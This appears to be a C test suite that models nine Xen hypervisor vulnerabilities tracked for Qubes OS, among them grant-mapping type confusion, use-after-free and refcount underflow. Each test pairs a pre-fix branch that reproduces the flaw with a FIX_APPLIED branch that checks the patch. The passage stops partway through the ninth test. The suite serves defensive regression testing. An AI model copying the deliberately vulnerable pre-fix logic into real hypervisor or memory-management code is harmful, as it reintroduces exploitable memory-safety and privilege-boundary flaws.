/*
 * Qubes OS 4.3.2 Cross-Boundary Program Counter (PC / RIP) Control Proof Suite
 * Lane 04: Upstream #11327 (11327-01..09), H10-02 (Advisory 22), and C xenstored
 *          talloc heap UAFs (Advisory 26 + p1-xen-419/{0010,0017,0018}).
 *
 * STRICTLY NON-WEAPONIZED: Zero shellcode, zero ROP chains, zero offensive
 * payloads. Uses common/pc_guard.h fork+sigaltstack fault-site RIP/opcode
 * auditor and benign atomic canary callback (pc_canary_observer).
 *
 * Build modes:
 *   Pre-fix  (pc_guard):  gcc -O2 -g -Wall -Wextra -Werror test_pc_11327_xen_and_xenstored.c
 *   Post-fix (pc_guard):  gcc -O2 -g -Wall -Wextra -Werror -DFIX_APPLIED test_pc_11327_xen_and_xenstored.c
 *   Pre-fix  (sanitizer): gcc -O2 -g -Wall -Wextra -Werror -fsanitize=address,undefined test_pc_11327_xen_and_xenstored.c
 *   Post-fix (sanitizer): gcc -O2 -g -Wall -Wextra -Werror -fsanitize=address,undefined -DFIX_APPLIED test_pc_11327_xen_and_xenstored.c
 */

#include "../../common/pc_guard.h"

#include <stdbool.h>
#include <stddef.h>
#include <sys/mman.h>

#if defined(__SANITIZE_ADDRESS__)
#define LANE04_HAS_ASAN 1
#elif defined(__has_feature)
#if __has_feature(address_sanitizer)
#define LANE04_HAS_ASAN 1
#endif
#endif
#ifndef LANE04_HAS_ASAN
#define LANE04_HAS_ASAN 0
#endif

typedef struct {
    int defect_triggered;
    int post_fix_verified;
    int qubes_r43_gate_blocked;
    uint64_t detail_a;
    uint64_t detail_b;
} lane04_shared_t;

__attribute__((noinline))
static void *lane04_raw_alloc(size_t sz) {
    void *p = malloc(sz);
    if (!p) {
        abort();
    }
    asm volatile("" : "+r"(p) : : "memory");
    return p;
}

__attribute__((noinline))
static void lane04_raw_free(void *p) {
    asm volatile("" : "+r"(p) : : "memory");
    free(p);
}

/* ==========================================================================
 * 01. 11327-01 (XEN-419-M5-02 / XSA-543 / QSB-126):
 *     xen/arch/x86/hvm/grant_table.c: replace_grant_p2m_mapping()
 * ========================================================================== */

typedef enum {
    P2M_INVALID = 0,
    P2M_RAM_RW,
    P2M_RAM_RO,
    P2M_MMIO_DIRECT,
    P2M_IOREQ_SERVER,
    P2M_GRANT_MAP_RW,
    P2M_GRANT_MAP_RO,
    P2M_MAP_FOREIGN
} xen_p2m_type_t;

#define XEN_GNTMAP_HOST_MAP  (1U << 1)
#define XEN_GNTMAP_READONLY  (1U << 2)
#define XEN_GNTST_OKAY          0
#define XEN_GNTST_GENERAL_ERROR (-1)
#define XEN_GNTST_BAD_PAGE      (-9)

typedef struct {
    uint64_t mfn;
    xen_p2m_type_t type;
    uint64_t *backing;
} sim_p2m_slot_t;

#ifndef FIX_APPLIED
static inline bool xen_p2m_is_grant(xen_p2m_type_t t) {
    return t == P2M_GRANT_MAP_RW || t == P2M_GRANT_MAP_RO;
}
#endif

__attribute__((noinline))
static int xen_replace_grant_p2m_mapping(sim_p2m_slot_t *p2m, size_t nr_gfns,
                                         uint64_t addr, uint64_t frame,
                                         uint64_t new_gpaddr, unsigned int flags) {
    unsigned long gfn = (unsigned long)(addr >> 12);
    xen_p2m_type_t type;
#ifdef FIX_APPLIED
    xen_p2m_type_t expected_type =
        (flags & XEN_GNTMAP_READONLY) ? P2M_GRANT_MAP_RO : P2M_GRANT_MAP_RW;
#endif
    if (new_gpaddr != 0 || gfn >= nr_gfns) {
        return XEN_GNTST_GENERAL_ERROR;
    }
    type = p2m[gfn].type;
#ifdef FIX_APPLIED
    if (type != expected_type || p2m[gfn].mfn != frame) {
        return XEN_GNTST_GENERAL_ERROR;
    }
#else
    (void)flags;
    if (!xen_p2m_is_grant(type) || p2m[gfn].mfn != frame) {
        return XEN_GNTST_GENERAL_ERROR;
    }
#endif
    p2m[gfn].type = P2M_INVALID;
    p2m[gfn].mfn = 0;
    p2m[gfn].backing = NULL;
    return XEN_GNTST_OKAY;
}

static void subtest_01_hvm_grant_p2m_type(void *arg) {
    lane04_shared_t *sh = (lane04_shared_t *)arg;
    uint64_t *grant_frame = (uint64_t *)lane04_raw_alloc(4096);
    sim_p2m_slot_t p2m[4];
    int writable_type_refs = 0;

    memset(p2m, 0, sizeof(p2m));
    pc_poison_with_canary_fn(grant_frame, 4096);

    /* HVM guest maps writable grant MFN=0x55 both RW (gfn=1) and RO (gfn=2). */
    p2m[1].mfn = 0x55;
    p2m[1].type = P2M_GRANT_MAP_RW;
    p2m[1].backing = grant_frame;
    writable_type_refs++;

    p2m[2].mfn = 0x55;
    p2m[2].type = P2M_GRANT_MAP_RO;
    p2m[2].backing = grant_frame;

    /* Guest unmaps the RW grant handle (flags lacks GNTMAP_READONLY) at gfn=2 (RO). */
    int rc = xen_replace_grant_p2m_mapping(p2m, 4, 2ULL << 12, 0x55, 0, XEN_GNTMAP_HOST_MAP);
    if (rc == XEN_GNTST_OKAY) {
        /* unmap_common() drops PGT_writable_page & GTF_writing on RW handle. */
        writable_type_refs--;
    }

    if (writable_type_refs == 0) {
        /* Grantor observes zero writable refs and reclaims/frees the frame. */
        pc_poison_with_canary_fn(grant_frame, 4096);
        lane04_raw_free(grant_frame);
        grant_frame = NULL;
    }

    /* If gfn=1 still holds P2M_GRANT_MAP_RW, guest retains hardware EPT write access! */
    if (writable_type_refs == 0 && p2m[1].type == P2M_GRANT_MAP_RW && p2m[1].backing != NULL) {
        sh->defect_triggered = 1;
        /* Stale EPT RW write: caught by ASan as heap-UAF WRITE; data-only in Ring -1. */
        p2m[1].backing[0] = 0x4433221100fedcbaULL;
        sh->detail_a = p2m[1].backing[0];
        return;
    }

#ifdef FIX_APPLIED
    if (rc == XEN_GNTST_GENERAL_ERROR && writable_type_refs == 1 &&
        p2m[1].type == P2M_GRANT_MAP_RW && p2m[2].type == P2M_GRANT_MAP_RO) {
        int rc_ro = xen_replace_grant_p2m_mapping(p2m, 4, 2ULL << 12, 0x55, 0,
                                                  XEN_GNTMAP_HOST_MAP | XEN_GNTMAP_READONLY);
        int rc_rw = xen_replace_grant_p2m_mapping(p2m, 4, 1ULL << 12, 0x55, 0,
                                                  XEN_GNTMAP_HOST_MAP);
        if (rc_ro == XEN_GNTST_OKAY && rc_rw == XEN_GNTST_OKAY) {
            writable_type_refs--;
            sh->post_fix_verified = 1;
        }
    }
#endif
    if (grant_frame) {
        lane04_raw_free(grant_frame);
    }
}

/* ==========================================================================
 * 02. 11327-02 (XEN-419-W22-01):
 *     xen/arch/x86/domain.c + arch/x86/time.c: vcpu_time_info area UAF
 *     Verified against xen-syms update_secondary_system_time (0 indirect calls):
 *     pure 32-byte numeric timestamp struct write.
 * ========================================================================== */

struct xen_vcpu_time_info {
    uint32_t version;
    uint32_t pad0;
    uint64_t tsc_timestamp;
    uint64_t system_time;
    uint32_t tsc_to_system_mul;
    int8_t   tsc_shift;
    uint8_t  flags;
    uint8_t  pad1[2];
};

typedef char assert_vcpu_time_info_32b[(sizeof(struct xen_vcpu_time_info) == 32) ? 1 : -1];

struct sim_vcpu {
    unsigned int vcpu_id;
    struct xen_vcpu_time_info *time_guest_area_map;
};

__attribute__((noinline))
static void xen_write_time_guest_area(struct xen_vcpu_time_info *map,
                                      const struct xen_vcpu_time_info *src) {
    /* Mirrors xen-syms 0xffff82d040322e68..0xffff82d040322e91 (0 indirect calls). */
    __atomic_store_n(&map->version, src->version, __ATOMIC_RELEASE);
    *map = *src;
    __atomic_store_n(&map->version, src->version + 1U, __ATOMIC_RELEASE);
}

__attribute__((noinline))
static void xen_force_update_vcpu_system_time(struct sim_vcpu *v) {
    struct xen_vcpu_time_info u;
    memset(&u, 0, sizeof(u));
    u.version = 3U;
    u.tsc_timestamp = 0x1122334455667788ULL;
    u.system_time = 0x00000002540be400ULL;
    u.tsc_to_system_mul = 0x80000000U;
    u.tsc_shift = -1;
    u.flags = 1U;

    if (v->time_guest_area_map) {
        xen_write_time_guest_area(v->time_guest_area_map, &u);
    }
}

__attribute__((noinline))
static void xen_do_vcpu_op_register_time_mem_area(struct sim_vcpu *current_v,
                                                  struct sim_vcpu *target_v) {
#ifdef FIX_APPLIED
    if (target_v == current_v) {
        xen_force_update_vcpu_system_time(target_v);
    }
#else
    (void)current_v;
    xen_force_update_vcpu_system_time(target_v);
#endif
}

static void subtest_02_vcpu_time_uaf(void *arg) {
    lane04_shared_t *sh = (lane04_shared_t *)arg;
    struct xen_vcpu_time_info *v0_area =
        (struct xen_vcpu_time_info *)lane04_raw_alloc(sizeof(*v0_area));
    struct xen_vcpu_time_info *v1_area =
        (struct xen_vcpu_time_info *)lane04_raw_alloc(sizeof(*v1_area));
    struct sim_vcpu v0 = {0, v0_area};
    struct sim_vcpu v1 = {1, v1_area};

    memset(v0_area, 0, sizeof(*v0_area));
    pc_poison_with_canary_fn(v1_area, sizeof(*v1_area));

    /*
     * Concurrent VCPUOP_register_vcpu_time_phys_area unmaps and frees v1 area
     * while v0 executes unlocked VCPUOP_register_vcpu_time_memory_area on v1.
     */
    lane04_raw_free(v1_area);

#ifndef FIX_APPLIED
    sh->defect_triggered = 1;
#endif
    xen_do_vcpu_op_register_time_mem_area(&v0, &v1);
    v1.time_guest_area_map = NULL;

    /* Current vCPU self-update must still work post-fix. */
    xen_do_vcpu_op_register_time_mem_area(&v0, &v0);
#ifdef FIX_APPLIED
    if (v0_area->version == 4U && v0_area->tsc_timestamp == 0x1122334455667788ULL) {
        sh->post_fix_verified = 1;
    }
#endif
    lane04_raw_free(v0_area);
}

/* ==========================================================================
 * 03. 11327-03 (W2-1-01):
 *     xen/common/compat/memory.c: compat_memory_op() uninitialized xlat BUG_ON
 * ========================================================================== */

__attribute__((noinline))
static int xen_compat_memory_op_increase_rsrv(bool target_translated,
                                              uint64_t *per_vcpu_xlat_space,
                                              uint32_t *guest_compat_extents,
                                              unsigned int nr_extents) {
    uint64_t *nat_extents = NULL;
#ifdef FIX_APPLIED
    bool skip_extent_xlat = target_translated;
    if (!skip_extent_xlat) {
        memset(per_vcpu_xlat_space, 0, nr_extents * sizeof(uint64_t));
        nat_extents = per_vcpu_xlat_space;
    }
#else
    /* Pre-fix: per_vcpu_xlat_space left uninitialized with stale 64-bit values! */
    nat_extents = per_vcpu_xlat_space;
#endif

    /* do_memory_op(XENMEM_increase_reservation): PV writes MFNs; PVH/HVM does NOT. */
    if (!target_translated && nat_extents) {
        for (unsigned int i = 0; i < nr_extents; i++) {
            nat_extents[i] = 0x00012000ULL + i;
        }
    }

    /* Copyback to 32-bit compat extent list with BUG_ON truncation check. */
    if (nat_extents) {
        for (unsigned int i = 0; i < nr_extents; i++) {
            uint32_t pfn = (uint32_t)nat_extents[i];
            if ((uint64_t)pfn != nat_extents[i]) {
                /* BUG_ON(pfn != nat.rsrv->extent_start.p[i]) -> deterministic ud2 */
                __builtin_trap();
            }
            guest_compat_extents[i] = pfn;
        }
    }
    return (int)nr_extents;
}

static void subtest_03_compat_memory_xlat(void *arg) {
    lane04_shared_t *sh = (lane04_shared_t *)arg;
    uint64_t xlat_space[4];
    uint32_t compat_out[4] = {0, 0, 0, 0};

    /* Poison per-vCPU xlat buffer with 64-bit canary fn address (non-zero high 32b). */
    pc_poison_with_canary_fn(xlat_space, sizeof(xlat_space));

#ifndef FIX_APPLIED
    sh->defect_triggered = 1;
#endif
    int rc_pvh = xen_compat_memory_op_increase_rsrv(true, xlat_space, compat_out, 4);

    pc_poison_with_canary_fn(xlat_space, sizeof(xlat_space));
    int rc_pv = xen_compat_memory_op_increase_rsrv(false, xlat_space, compat_out, 4);

#ifdef FIX_APPLIED
    if (rc_pvh == 4 && rc_pv == 4 && compat_out[0] == 0x12000U && compat_out[3] == 0x12003U) {
        sh->post_fix_verified = 1;
    }
#else
    (void)rc_pvh;
    (void)rc_pv;
#endif
}

/* ==========================================================================
 * 04. 11327-04 (W2-1-02):
 *     xen/arch/x86/domain.c: arch_domain_soft_reset() shared_info refcount
 * ========================================================================== */

#define XEN_PGC_XEN_HEAP   (1ULL << 62)
#define XEN_PGC_ALLOCATED  (1ULL << 63)
#define XEN_PGC_COUNT_MASK ((1ULL << 32) - 1ULL)

struct sim_page_info {
    uint64_t count_info;
    int owner_domid;
    void *va;
};

__attribute__((noinline))
static int xen_page_get_owner_and_reference(struct sim_page_info *pg) {
    uint64_t cnt = pg->count_info & XEN_PGC_COUNT_MASK;
    if (cnt == 0) {
        return -1; /* No reference held -> cannot acquire ref */
    }
    pg->count_info++;
    return pg->owner_domid;
}

__attribute__((noinline))
static void xen_put_page(struct sim_page_info *pg) {
    uint64_t cnt = pg->count_info & XEN_PGC_COUNT_MASK;
    if (cnt == 0) {
        /* Refcount underflow into PGC_state_free on PGC_xen_heap page -> BUG()! */
        __builtin_trap();
    }
    pg->count_info--;
}

__attribute__((noinline))
static int xen_arch_domain_soft_reset(int domid, struct sim_page_info *shared_info_pg) {
    int owner = xen_page_get_owner_and_reference(shared_info_pg);
#ifdef FIX_APPLIED
    if (owner != domid) {
        if (owner >= 0) {
            xen_put_page(shared_info_pg);
        }
        return -EINVAL;
    }
#else
    /* Release build: ASSERT(owner == d) compiled out; falls through to exit_put_page! */
    (void)domid;
    (void)owner;
#endif
    /* Normal soft-reset shared_info replacement work ... */
    xen_put_page(shared_info_pg);
    return 0;
}

static void subtest_04_soft_reset_shared_info_refcount(void *arg) {
    lane04_shared_t *sh = (lane04_shared_t *)arg;
    void *shinfo_buf = lane04_raw_alloc(4096);
    pc_poison_with_canary_fn(shinfo_buf, 4096);

    /* Guest previously dropped PGC_allocated ref via XENMEM_decrease_reservation. */
    struct sim_page_info dropped_pg = {XEN_PGC_XEN_HEAP | 0ULL, 7, shinfo_buf};

#ifndef FIX_APPLIED
    sh->defect_triggered = 1;
#endif
    int rc_bad = xen_arch_domain_soft_reset(7, &dropped_pg);

    struct sim_page_info live_pg = {XEN_PGC_XEN_HEAP | XEN_PGC_ALLOCATED | 1ULL, 7, shinfo_buf};
    int rc_ok = xen_arch_domain_soft_reset(7, &live_pg);

#ifdef FIX_APPLIED
    if (rc_bad == -EINVAL && dropped_pg.count_info == XEN_PGC_XEN_HEAP &&
        rc_ok == 0 && (live_pg.count_info & XEN_PGC_COUNT_MASK) == 1ULL) {
        sh->post_fix_verified = 1;
    }
#else
    (void)rc_bad;
    (void)rc_ok;
#endif
    lane04_raw_free(shinfo_buf);
}

/* ==========================================================================
 * 05. 11327-05 (W22-02):
 *     xen/arch/x86/pv/emul-priv-op.c + decode.c: pv_emulate_sw_interrupt()
 *     addr_size == 0 32-bit fetch truncation -> x86emul_decode() BUG()
 * ========================================================================== */

#define XEN_SEG_S    (1U << 4)
#define XEN_SEG_P    (1U << 7)
#define XEN_SEG_CODE (1U << 3)
#define XEN_SEG_L    (1U << 13)
#define XEN_SEG_DB   (1U << 14)

struct sim_pv_swint_env {
    uint8_t high_rip_bytes[16];  /* True 64-bit guest RIP @ 0x100400000: CD 80 */
    uint8_t low_alias_bytes[64]; /* Truncated 32-bit alias @ 0x00400000: 01 00 (ADD ModR/M) */
    int cpu_policy_present;
};

__attribute__((noinline))
static int xen_pv_emulate_sw_interrupt(struct sim_pv_swint_env *env,
                                       uint64_t guest_rip, unsigned int cs_ar) {
    unsigned int addr_size = 0;
    const void *cpu_policy = NULL;

#ifdef FIX_APPLIED
    cpu_policy = &env->cpu_policy_present;
    if (!(cs_ar & XEN_SEG_S) || !(cs_ar & XEN_SEG_P) || !(cs_ar & XEN_SEG_CODE)) {
        return -EINVAL;
    }
    addr_size = (cs_ar & XEN_SEG_L) ? 64U : (cs_ar & XEN_SEG_DB) ? 32U : 16U;
#else
    if (!(cs_ar & XEN_SEG_S) || !(cs_ar & XEN_SEG_P) || !(cs_ar & XEN_SEG_CODE)) {
        return -EINVAL;
    }
#endif

    /* pv_emul_virt_to_linear(): truncates linear address to 32 bits when addr_size < 64! */
    uint64_t fetch_linear = (addr_size < 64U) ? (uint32_t)guest_rip : guest_rip;
    const uint8_t *insn =
        (fetch_linear == 0x100400000ULL) ? env->high_rip_bytes : env->low_alias_bytes;

    /* x86emul_decode(): CD imm8 has no ModR/M; 0x01 has ModR/M and switches on def_ad_bytes */
    if (insn[0] == 0xcdU) {
        return (cpu_policy != NULL && addr_size == 64U) ? 0 : -EINVAL;
    }
    if (insn[0] == 0x01U) {
        unsigned int def_ad_bytes = addr_size / 8U;
        switch (def_ad_bytes) {
        case 2:
        case 4:
        case 8:
            return -EACCES; /* Not a software interrupt */
        default:
            /* decode.c:1125: BUG() when def_ad_bytes == 0! */
            __builtin_trap();
        }
    }
    return -EINVAL;
}

static void subtest_05_pv_sw_interrupt_addr_size(void *arg) {
    lane04_shared_t *sh = (lane04_shared_t *)arg;
    struct sim_pv_swint_env env;
    memset(&env, 0, sizeof(env));
    pc_poison_with_canary_fn(env.low_alias_bytes, sizeof(env.low_alias_bytes));
    env.low_alias_bytes[0] = 0x01U; /* ADD r/m, r -> triggers ModR/M decode */
    env.low_alias_bytes[1] = 0x00U;
    env.high_rip_bytes[0] = 0xcdU;  /* INT $0x80 */
    env.high_rip_bytes[1] = 0x80U;
    env.cpu_policy_present = 1;

#ifndef FIX_APPLIED
    sh->defect_triggered = 1;
#endif
    int rc = xen_pv_emulate_sw_interrupt(
        &env, 0x100400000ULL, XEN_SEG_S | XEN_SEG_P | XEN_SEG_CODE | XEN_SEG_L);
#ifdef FIX_APPLIED
    if (rc == 0) {
        sh->post_fix_verified = 1;
    }
#else
    (void)rc;
#endif
}

/* ==========================================================================
 * 06. 11327-06 (W22-04):
 *     xen/arch/x86/x86_emulate/x86_emulate.c:7407: VEX/EVEX vcvtps2ph
 *     missing get_fpu() -> Ring -1 #NM trap on stmxcsr when CR0.TS == 1
 * ========================================================================== */

#define X86EMUL_OKAY         0
#define X86EMUL_UNHANDLEABLE 1
#define X86EMUL_FPU_YMM      2
#define X86EMUL_FPU_ZMM      4

struct sim_x86emul_fpu_ctx {
    int hw_cr0_ts;
    int get_fpu_called;
    int (*get_fpu_cb)(struct sim_x86emul_fpu_ctx *ctx, int type);
    uint8_t mmval[64];
};

static int sim_valid_get_fpu(struct sim_x86emul_fpu_ctx *ctx, int type) {
    (void)type;
    ctx->get_fpu_called++;
    ctx->hw_cr0_ts = 0; /* clts */
    return X86EMUL_OKAY;
}

__attribute__((noinline))
static int xen_emulate_vcvtps2ph(struct sim_x86emul_fpu_ctx *ctx, bool evex) {
#ifdef FIX_APPLIED
    int fpu_type = evex ? X86EMUL_FPU_ZMM : X86EMUL_FPU_YMM;
    if (!ctx->get_fpu_cb) {
        return X86EMUL_UNHANDLEABLE;
    }
    int frc = ctx->get_fpu_cb(ctx, fpu_type);
    if (frc != X86EMUL_OKAY) {
        return frc;
    }
#else
    (void)evex;
#endif

    /* Pre-stub stmxcsr faults with #NM in Ring -1 whenever hardware CR0.TS == 1! */
    if (ctx->hw_cr0_ts != 0) {
        __builtin_trap();
    }
    memset(ctx->mmval, 0x3c, 16); /* 1.0f in IEEE-754 fp16 */
    return X86EMUL_OKAY;
}

static void subtest_06_vcvtps2ph_get_fpu(void *arg) {
    lane04_shared_t *sh = (lane04_shared_t *)arg;
    struct sim_x86emul_fpu_ctx ctx;
    memset(&ctx, 0, sizeof(ctx));
    pc_poison_with_canary_fn(ctx.mmval, sizeof(ctx.mmval));

    ctx.hw_cr0_ts = 1;
    ctx.get_fpu_cb = sim_valid_get_fpu;

#ifndef FIX_APPLIED
    sh->defect_triggered = 1;
#endif
    int rc_vex = xen_emulate_vcvtps2ph(&ctx, false);

    ctx.hw_cr0_ts = 1;
    int rc_evex = xen_emulate_vcvtps2ph(&ctx, true);

    struct sim_x86emul_fpu_ctx no_fpu_ctx;
    memset(&no_fpu_ctx, 0, sizeof(no_fpu_ctx));
    no_fpu_ctx.hw_cr0_ts = 1;
    no_fpu_ctx.get_fpu_cb = NULL;
    int rc_null = xen_emulate_vcvtps2ph(&no_fpu_ctx, false);

#ifdef FIX_APPLIED
    if (rc_vex == X86EMUL_OKAY && rc_evex == X86EMUL_OKAY &&
        ctx.get_fpu_called == 2 && rc_null == X86EMUL_UNHANDLEABLE) {
        sh->post_fix_verified = 1;
    }
#else
    (void)rc_vex;
    (void)rc_evex;
    (void)rc_null;
#endif
}

/* ==========================================================================
 * 07. 11327-07 (M5-03 / W22-03):
 *     xen/common/ioreq.c:1011,1271: unmapped s->ioreq.va == NULL dereference
 *     Verified against xen-syms ioreq_send @ 0xffff82d040229e68:
 *     pure data load/store at NULL + vcpu_id*32 + 0x1e (0 indirect calls).
 * ========================================================================== */

#define XEN_IOREQ_STATUS_HANDLED   0
#define XEN_IOREQ_STATUS_UNHANDLED 1

struct xen_ioreq_entry {
    uint64_t addr;      /* +0x00 */
    uint64_t data;      /* +0x08 */
    uint32_t count;     /* +0x10 */
    uint32_t size;      /* +0x14 */
    uint32_t vp_eport;  /* +0x18 */
    uint16_t _pad0;     /* +0x1c */
    uint8_t  state;     /* +0x1e */
    uint8_t  type;      /* +0x1f */
};

typedef char assert_ioreq_entry_32b[(sizeof(struct xen_ioreq_entry) == 32) ? 1 : -1];

struct xen_shared_iopage {
    struct xen_ioreq_entry vcpu_ioreq[16];
};

struct sim_ioreq_server {
    struct xen_shared_iopage *ioreq_va;
    void *bufioreq_va;
    bool handle_bufioreq;
    bool enabled;
};

__attribute__((noinline))
static int xen_ioreq_server_set_state(struct sim_ioreq_server *s, bool enabled) {
#ifdef FIX_APPLIED
    if (enabled && (!s->ioreq_va || (s->handle_bufioreq && !s->bufioreq_va))) {
        return -EINVAL;
    }
#endif
    s->enabled = enabled;
    return 0;
}

__attribute__((noinline))
static int xen_ioreq_send(struct sim_ioreq_server *s, unsigned int vcpu_id,
                          const struct xen_ioreq_entry *proto) {
#ifdef FIX_APPLIED
    if (!s->enabled || !s->ioreq_va) {
        return XEN_IOREQ_STATUS_UNHANDLED;
    }
#endif
    struct xen_ioreq_entry *p = &s->ioreq_va->vcpu_ioreq[vcpu_id];
    if ((p->state & 0xfU) != 0U) {
        return XEN_IOREQ_STATUS_UNHANDLED;
    }
    *p = *proto;
    p->state = 1U;
    return XEN_IOREQ_STATUS_HANDLED;
}

static void subtest_07_ioreq_null_va(void *arg) {
    lane04_shared_t *sh = (lane04_shared_t *)arg;
    struct xen_shared_iopage *mapped_page =
        (struct xen_shared_iopage *)lane04_raw_alloc(sizeof(*mapped_page));
    pc_poison_with_canary_fn(mapped_page, sizeof(*mapped_page));

    struct sim_ioreq_server s;
    memset(&s, 0, sizeof(s));
    s.ioreq_va = NULL;
    s.bufioreq_va = NULL;
    s.handle_bufioreq = true;

    struct xen_ioreq_entry proto;
    memset(&proto, 0, sizeof(proto));
    proto.addr = 0xcf8;
    proto.size = 4;
    proto.count = 1;

#ifndef FIX_APPLIED
    sh->defect_triggered = 1;
#endif
    int rc_en = xen_ioreq_server_set_state(&s, true);
    asm volatile("" : "+m"(s));
    int rc_send_unmapped = xen_ioreq_send(&s, 0, &proto);

    /* Now map pages properly and verify normal ioreq operation. */
    memset(mapped_page, 0, sizeof(*mapped_page));
    s.ioreq_va = mapped_page;
    s.bufioreq_va = mapped_page;
    int rc_en_ok = xen_ioreq_server_set_state(&s, true);
    int rc_send_ok = xen_ioreq_send(&s, 0, &proto);

#ifdef FIX_APPLIED
    if (rc_en == -EINVAL && rc_send_unmapped == XEN_IOREQ_STATUS_UNHANDLED &&
        rc_en_ok == 0 && rc_send_ok == XEN_IOREQ_STATUS_HANDLED &&
        mapped_page->vcpu_ioreq[0].state == 1U) {
        sh->post_fix_verified = 1;
    }
#else
    (void)rc_en;
    (void)rc_send_unmapped;
    (void)rc_en_ok;
    (void)rc_send_ok;
#endif
    lane04_raw_free(mapped_page);
}

/* ==========================================================================
 * 08. 11327-08 (W2-1-03):
 *     xen/arch/x86/mm/p2m-pod.c + p2m-ept.c + p2m-pt.c + asm/p2m.h:1032:
 *     PoD superpage reclaim on p2m_ioreq_server -> BUG_ON(level > 1) & L1 teardown
 * ========================================================================== */

struct sim_p2m_domain {
    unsigned int ioreq_entry_count;
    unsigned int nr_foreign;
    xen_p2m_type_t l1_types[512];
    uint8_t *page_data[2];
};

#ifndef FIX_APPLIED
static inline bool xen_p2m_is_ram(xen_p2m_type_t t) {
    return t == P2M_RAM_RW || t == P2M_RAM_RO || t == P2M_IOREQ_SERVER;
}
#else
static inline bool xen_p2m_is_pageable(xen_p2m_type_t t) {
    return t == P2M_RAM_RW;
}
#endif

__attribute__((noinline))
static int xen_p2m_entry_modify(struct sim_p2m_domain *p2m, xen_p2m_type_t nt,
                                xen_p2m_type_t ot, unsigned int level) {
    if (level == 0) {
        __builtin_trap();
    }
    if (level > 1 && (nt == P2M_IOREQ_SERVER || nt == P2M_MAP_FOREIGN)) {
        /* asm/p2m.h:1032: BUG_ON(level > 1 && (nt == p2m_ioreq_server || ...)) */
        __builtin_trap();
    }
    if (level != 1 || nt == ot) {
        return 0;
    }
    if (nt == P2M_IOREQ_SERVER) {
        p2m->ioreq_entry_count++;
    } else if (nt == P2M_MAP_FOREIGN) {
        p2m->nr_foreign++;
    }
    if (ot == P2M_IOREQ_SERVER) {
        if (p2m->ioreq_entry_count == 0) {
            __builtin_trap();
        }
        p2m->ioreq_entry_count--;
    } else if (ot == P2M_MAP_FOREIGN) {
        if (p2m->nr_foreign == 0) {
            __builtin_trap();
        }
        p2m->nr_foreign--;
    }
    return 0;
}

__attribute__((noinline))
static void xen_p2m_pod_zero_check_superpage(struct sim_p2m_domain *p2m) {
    xen_p2m_type_t type0 = p2m->l1_types[0];
    for (unsigned int i = 0; i < 512; i++) {
        xen_p2m_type_t t = p2m->l1_types[i];
#ifdef FIX_APPLIED
        if (!xen_p2m_is_pageable(t)) {
            return;
        }
#else
        if (!xen_p2m_is_ram(t)) {
            return;
        }
#endif
        if (t != type0) {
            return;
        }
    }

    /* Quick check on page 0 passes (zeroed), full scan hits non-zero on page 1 -> rollback! */
    bool all_zero = true;
    for (size_t b = 0; b < 4096; b++) {
        if (p2m->page_data[0][b] != 0 || p2m->page_data[1][b] != 0) {
            all_zero = false;
            break;
        }
    }
    if (!all_zero) {
        /* Rollback attempts 2MiB superpage (level = 2) with type0! */
        (void)xen_p2m_entry_modify(p2m, type0, P2M_INVALID, 2);
    }
}

__attribute__((noinline))
static void xen_ept_free_l1_entry(struct sim_p2m_domain *p2m) {
#ifdef FIX_APPLIED
    for (unsigned int i = 0; i < 512; i++) {
        if (p2m->l1_types[i] != P2M_INVALID) {
            (void)xen_p2m_entry_modify(p2m, P2M_INVALID, p2m->l1_types[i], 1);
            p2m->l1_types[i] = P2M_INVALID;
        }
    }
#else
    (void)p2m;
#endif
}

static void subtest_08_p2m_pod_superpage(void *arg) {
    lane04_shared_t *sh = (lane04_shared_t *)arg;
    struct sim_p2m_domain p2m;
    memset(&p2m, 0, sizeof(p2m));
    p2m.page_data[0] = (uint8_t *)lane04_raw_alloc(4096);
    p2m.page_data[1] = (uint8_t *)lane04_raw_alloc(4096);
    memset(p2m.page_data[0], 0, 4096);
    pc_poison_with_canary_fn(p2m.page_data[1], 4096);

    for (unsigned int i = 0; i < 512; i++) {
        p2m.l1_types[i] = P2M_IOREQ_SERVER;
        p2m.ioreq_entry_count++;
    }

#ifndef FIX_APPLIED
    sh->defect_triggered = 1;
#endif
    xen_p2m_pod_zero_check_superpage(&p2m);

    /* Also test L1 foreign + ioreq accounting on superpage overwrite teardown. */
    p2m.l1_types[511] = P2M_MAP_FOREIGN;
    p2m.ioreq_entry_count--;
    p2m.nr_foreign++;
    xen_ept_free_l1_entry(&p2m);

#ifdef FIX_APPLIED
    if (p2m.ioreq_entry_count == 0 && p2m.nr_foreign == 0) {
        sh->post_fix_verified = 1;
    }
#endif
    lane04_raw_free(p2m.page_data[0]);
    lane04_raw_free(p2m.page_data[1]);
}

/* ==========================================================================
 * 09. 11327-09 (W2-1-04):
 *     xen/common/grant_table.c:516: get_paged_frame() writable grant access
 *     to p2m_ram_ro / p2m_ioreq_server and unhandled -EPERM ASSERT_UNREACHABLE
 * ========================================================================== */

__attribute__((noinline))
static int xen_check_get_page_from_gfn(xen_p2m_type_t p2mt, struct sim_page_info *pg) {
    if (p2mt == P2M_MMIO_DIRECT) {
        return -EPERM;
    }
    if (p2mt == P2M_INVALID) {
        return -EINVAL;
    }
    pg->count_info++;
    return 0;
}

__attribute__((noinline))
static int xen_get_paged_frame(xen_p2m_type_t p2mt, bool readonly,
                               struct sim_page_info *pg, struct sim_page_info **out_pg) {
    *out_pg = NULL;
    int rc = xen_check_get_page_from_gfn(p2mt, pg);
    switch (rc) {
    case 0:
        break;
    case -EINVAL:
#ifdef FIX_APPLIED
    case -EPERM:
#endif
        return XEN_GNTST_BAD_PAGE;
    default:
        /* ASSERT_UNREACHABLE() in debug / fallthrough hazard on -EPERM */
        __builtin_trap();
    }

#ifdef FIX_APPLIED
    if (p2mt == P2M_MAP_FOREIGN ||
        (!readonly && (p2mt == P2M_RAM_RO || p2mt == P2M_IOREQ_SERVER))) {
        xen_put_page(pg);
        return XEN_GNTST_BAD_PAGE;
    }
#else
    (void)readonly;
    if (p2mt == P2M_MAP_FOREIGN) {
        xen_put_page(pg);
        return XEN_GNTST_BAD_PAGE;
    }
#endif
    *out_pg = pg;
    return XEN_GNTST_OKAY;
}

static void subtest_09_gnttab_ro_ioreq(void *arg) {
    lane04_shared_t *sh = (lane04_shared_t *)arg;
    uint64_t *ro_buf = (uint64_t *)lane04_raw_alloc(4096);
    pc_poison_with_canary_fn(ro_buf, 4096);
    struct sim_page_info ro_pg = {XEN_PGC_ALLOCATED | 1ULL, 3, ro_buf};
    struct sim_page_info *acquired = NULL;

